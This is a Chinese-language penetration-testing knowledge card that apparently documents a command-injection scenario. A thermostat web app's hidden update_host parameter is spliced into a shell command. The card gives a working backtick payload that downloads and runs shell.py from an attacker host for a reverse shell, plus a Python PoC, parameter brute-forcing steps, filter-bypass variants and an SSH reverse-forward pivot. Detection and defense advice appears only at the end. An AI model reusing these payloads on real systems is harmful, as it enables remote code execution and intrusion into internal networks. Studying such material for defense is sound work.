---
id: web-generic-command-injection-update-host-backtick-hidden-param
title: 更新检查接口隐藏参数 update_host 拼进 shell 命令：反引号命令替换 localhos`wget …`t 反弹 shell，Turbo Intruder 参数名爆破 + DNS 回连发现
type: scenario
domain: web
path: web/generic
technique: hidden-host-param-backtick-command-substitution-rce
tags:
- command-injection
- backtick
- command-substitution
- hidden-parameter
- parameter-discovery
- turbo-intruder
- dns-callback
- reverse-shell
- flask
- update
- wget
- docker
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1331
  verified_at: '2026-12-16T20:11:55+08:00'
  notes: 已对照原文与图片核对：/update 回显 Connecting to http://test:5000/、Turbo Intruder 以参数名+外带域名爆破并按 500 状态码发现 port、port 0-65535 枚举无效、port=password@myserver.com:80 返回 500、下划线命名提示后 update_host=test 生效、反引号命令注入与反弹 shell 请求（localhos`wget...`t）、ssh -R 横向转发均与原文一致；原文仅称注入 sleep 命令成功，未给出 sleep+5 与约 5 秒延迟的数值（卡中为示意重建）；dedup 判 new；未设 affected_versions；未复跑。
url: /docs/web/generic/web-generic-command-injection-update-host-backtick-hidden-param/
draft: false
kb_aliases:
- update_host 命令注入
- 反引号命令替换注入
- 隐藏参数命令注入
- 更新接口反弹 shell
- backtick command substitution
- update_host 参数
- Turbo Intruder 参数名爆破
- 恒温器 update 接口命令注入
---

## 一句话结论

恒温器 Web 应用的 `/update`（检查更新）接口除默认更新主机外还接受未在页面出现的 `update_host`、`port` 查询参数，并把它直接拼进一条经 shell 执行的命令里：`GET /update?port=80&update_host=localhos`wget+http://X.X.X.X:666/shell.py+-O+/tmp/.shell.py;python+/tmp/.shell.py;rm+-rf+/tmp/.shell.py`t` 中反引号段被 `/bin/sh` 当命令替换执行，从而在容器内拿到反弹 shell；隐藏参数名靠 Turbo Intruder 对 `GET /update?%s` 爆破（值填外带域名，按 500 状态码差分）配合下划线命名提示找到。

## 原理

- **接口行为**：未登录访问 `/update` 会 302 回首页；带登录会话访问时，页面输出类似 `Connecting to http://update.flitethermostat:5000/ and downloading update manifest ... Could not connect`——说明后端用字符串拼接把“更新主机 + 端口”代入一条 shell 命令（如 `curl/ping/wget http://<update_host>:<port>/...`），并通过 `os.system` / `popen` / `subprocess(..., shell=True)` 等经 shell 解释执行。
- **隐藏参数**：`/update` 的 `update_host`、`port` 不在前端页面出现，属于隐藏参数。参数名可用字典爆破：`GET /update?<name>=<外带域名>` 批量发出（Turbo Intruder），命中后按状态码差分（`port` 为 500 而其它为 200/302）或 DNS 回连（值设为 `turbo.d.<自己的域名>`，服务端若解析即留日志）识别；`update_host` 一词由下划线命名线索补出（原文先试了 `update_server`/`server_host`/`host_server` 均无效，`update_host=test` 后回显 `Connecting to http://test:5000/` 才确认）。
- **可注入点**：`update_host` 值未被 shell 元字符过滤（`port` 则被当整数，传 `password@host:80` 直接 500）。`update_host` 进命令后反引号 `` ` ``（命令替换）生效：`localhos\`CMD\`t` 被 shell 展开成 `localhost`（命令输出替换进去），`CMD` 内的 `;` 再分隔多条命令。
- **为什么用 `+`**：URL 查询串里空格用 `+` 编码，解码后 shell 收到 `localhos`wget http://X/shell.py -O /tmp/.shell.py;python /tmp/.shell.py;rm -rf /tmp/.shell.py`t`。
- **为什么套 `localhos…t`**：把命令替换夹在合法主机名中间，字符串整体仍像主机名（若程序对整体做别名/格式检查或拼 URL 也能过），且反引号不匹配任何“危险字符”黑名单样式检查。
- **落地后的横向**：容器内扫描发现同网段 `172.28.0.3:80` 是另一套发票应用；用 `ssh -fN -R *:81:172.28.0.3:80 root@VPS -p 32777` 反向转发把内网端口映射到本地，再用本地工具打内部应用（见关联卡）。

## 触发条件

- Web 端点（更新检查/诊断/连通性测试/版本对比等）把用户可控的 host、url、ping 目标之类参数拼进经 shell 执行的命令（`os.system`、`os.popen`、`subprocess(..., shell=True)`、Node `exec` 等），且未对 shell 元字符做转义/引号包裹。
- 参数值能通过 URL 查询传递（`$`、反引号、`;` 等未在入口被拦），且接口接受 URL 编码的 `+`/`%20` 作为空格。
- 默认参数被隐藏，但接口对未知查询参数不拒绝（多传参数照样处理）或存在可枚举的参数名。
- 攻击者已能访问该接口（本场景需登录后的 session cookie，登录态可另行获得）。
- 服务器能主动外联攻击者机器（wget 拉脚本/反弹），或至少能用 `sleep` 等内置命令做回显/盲测。

## 利用步骤

1. 路径爆破（如 dirsearch 大字典）命中 `/update`（未登录 302）。
2. 凭登录会话访问 `/update`，观察回显 `Connecting to http://<update 主机>:<port>/ and downloading update manifest ... Could not connect`，确认 host/port 参与外部请求。
3. 用 Turbo Intruder 对 `GET /update?%s` 批量发参数名（字典如 backslash-powered-scanner-params.txt），值统一填 `turbo.d.<自己的域名>`，按状态码/差异排序（`port` 返回 500）或看 DNS 日志，得到 `port` 参数。把 `port` 从 0 枚举到 65535 未发现其它服务；试 `port=password@myserver.com:80` 想借 URL userinfo 变 SSRF 失败（500，`port` 是整数）。
4. 依据下划线命名提示试 `update_host=test`，回显变成 `Connecting to http://test:5000/ ...`，确认可控制主机名。
5. 验证命令执行：`update_host=localhos`sleep+5`t`，响应延迟约 5 秒。
6. 反弹 shell：`update_host=localhos`wget+http://X.X.X.X:666/shell.py+-O+/tmp/.shell.py;python+/tmp/.shell.py;rm+-rf+/tmp/.shell.py`t`，`port=80`；连回后 `python -c 'import pty; pty.spawn("/bin/bash")'` 取交互 TTY。
7. 容器内侦察：看网段/路由，发现同网 172.28.0.3:80 的发票应用；用 SSH 远程转发 `ssh -fN -R *:81:172.28.0.3:80 root@VPS -p 32777` 把内网服务映射到自己机器再继续打（见关联卡）。

## PoC

原始请求（URL 中 `+` 即空格，反引号可保留或写成 `%60`）：

```http
GET /update?port=80&update_host=localhos`wget+http://X.X.X.X:666/shell.py+-O+/tmp/.shell.py;python+/tmp/.shell.py;rm+-rf+/tmp/.shell.py`t HTTP/1.1
Host: target
Cookie: session=<登录后的 flask session cookie>
```

Python 版：

```python
import requests

s = requests.Session()
s.cookies.set('session', '<登录后的 flask session cookie>')

attacker = '10.0.0.1:666'
inner = f'wget http://{attacker}/shell.py -O /tmp/.shell.py;python /tmp/.shell.py;rm -rf /tmp/.shell.py'
host = f'localhos`{inner}`t'          # 反引号命令替换，夹在 localhos..t 中间

# requests 会把反引号编码为 %60，服务端 URL 解码后仍是反引号
r = s.get('http://target/update', params={'port': '80', 'update_host': host}, timeout=10)
print(r.text)
```

注：PoC 按原文请求整理（`X.X.X.X`/伪造 cookie 为占位）；原文用 `sleep` 验证后直接 `wget` 拉 `shell.py` 执行；未在本机复跑。

## 变体与关联

- 同族命令注入（用户可控参数拼进 shell）：[[web-generic-command-injection-amp-decimal-ip-wget-reverse-shell]]（表名白名单只允许 `[a-z0-9&\s/]`，借 `&` 分隔 + 十进制 IP）、[[web-generic-command-injection-curl-url-option-injection-f-upload-file]]、[[web-generic-command-injection-longtask-name-blacklist-ifs-decimal-ip-wget-pipe]]、[[web-generic-command-injection-include-param-quote-newline-urlencoding]]、[[web-generic-command-injection-dc-calculator-bang-shell-escape]]、[[web-generic-command-injection-api-shell-semantics]]（判定是否经 shell：`os.system`/`popen` vs `execve` argv）。
- 隐藏参数发现：[[pentest-recon-error-driven-api-param-discovery]]、[[web-generic-sqli-arjun-hidden-param-intruder-diff-time-blind]]（按报错/时间差枚举参数名）。
- 横向转发：[[pentest-lateral-movement-ssh-remote-forward-reverse-pivot]]（`ssh -fN -R` 把内网端口映射到本地）。
- 变体：`$(cmd)` 替代反引号；`;`、`|`、`&&`、换行分隔；无回显时用 `sleep`/DNS/HTTP 回连做盲确认；过滤空格时用 `${IFS}`、`%09`、`$IFS$9`；过滤 `.` 时用十进制/八进制 IP 或 `http://0x7f000001`。
- 边界：参数经 `subprocess.run([...])` 列表形式不经 shell（反引号/`;` 无效）；对 host 做严格白名单/正则（只允许 `[a-z0-9.-]+`）；对接口做统一异常（500 差分不再明显）；服务器禁止外联（只能用盲侧信道）；`port` 这类强类型参数（int）不可注入。

## 检测与防御

- 检测：查询串里出现反引号/`$(`/`；`/`|`/`&&`/`%0a`/`${IFS}`；参数值里夹带 URL 与主机名（`localhos\`wget http://...\`t`）；`update_host`、`port` 这类隐藏参数被批量探测（同 URL 海量参数名 4xx/5xx）；应用服务器出站 DNS/HTTP 到陌生域名；`/update` 响应时间异常变长（`sleep`）。
- 防御：不要把用户输入拼进 shell 字符串——改用 `subprocess.run([...], shell=False)` 或直接网络库请求；对 host 做主机名白名单与严格正则（`^[A-Za-z0-9.-]+$`）并拒绝含元字符的值；`port` 用整数类型且范围校验；隐藏参数不能当安全措施；对更新/诊断等敏感端点加权限与审计日志、出站限流；用 SAST 扫 `os.system`/`popen`/`shell=True` 的字符串插值；容器最小权限、禁止访问 Docker socket、网络出站白名单。
